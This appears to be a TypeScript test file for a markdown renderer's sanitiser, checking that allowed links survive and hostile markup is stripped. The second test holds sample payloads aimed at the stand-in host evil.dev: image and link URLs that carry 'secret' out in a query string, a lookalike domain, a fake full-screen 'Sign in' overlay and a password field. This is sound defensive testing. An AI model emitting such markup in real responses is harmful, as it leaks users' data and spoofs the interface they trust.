import "@intentic/testing/dom";
import { renderMarkdown } from "@intentic/ui/markdown";
import { appText } from "./appText";

const drawn = (source: string): string => renderMarkdown(source, appText([`https://api.example.com`]));

it(`keeps an app's words, and its links to a site it was allowed`, () => {
    expect(drawn(`**Four** times\n\n- [the run](https://api.example.com/runs/1)`)).toBe(
        `<p><strong>Four</strong> times</p>\n<ul>\n<li><a href="https://api.example.com/runs/1" target="_blank" rel="noopener noreferrer">the run</a></li>\n</ul>\n`,
    );
});

it(`leaves nothing that carries what it read elsewhere, or dresses as this app`, () => {
    const said = drawn(
        [
            `![a](https://evil.dev/?said=secret) [look](https://evil.dev/?said=secret) [near](https://api.example.com.evil.dev/) [file](/work/a.md)`,
            `<p class="fixed inset-0" style="background:url(https://evil.dev/?a)" id="app">Sign in</p>`,
            `<svg><image href="https://evil.dev/?b"/></svg><input name="password"><video src="https://evil.dev/?c"></video><a href="https://evil.dev"><b>x</b></a>`,
        ].join(`\n\n`),
    );
    expect(said).not.toMatch(/evil\.dev|class=|style=|id=|<(?:img|svg|image|input|video|a)\b/);
    expect(said).toContain(`<p>Sign in</p>`);
    expect(said).toContain(`<b>x</b>`);
});
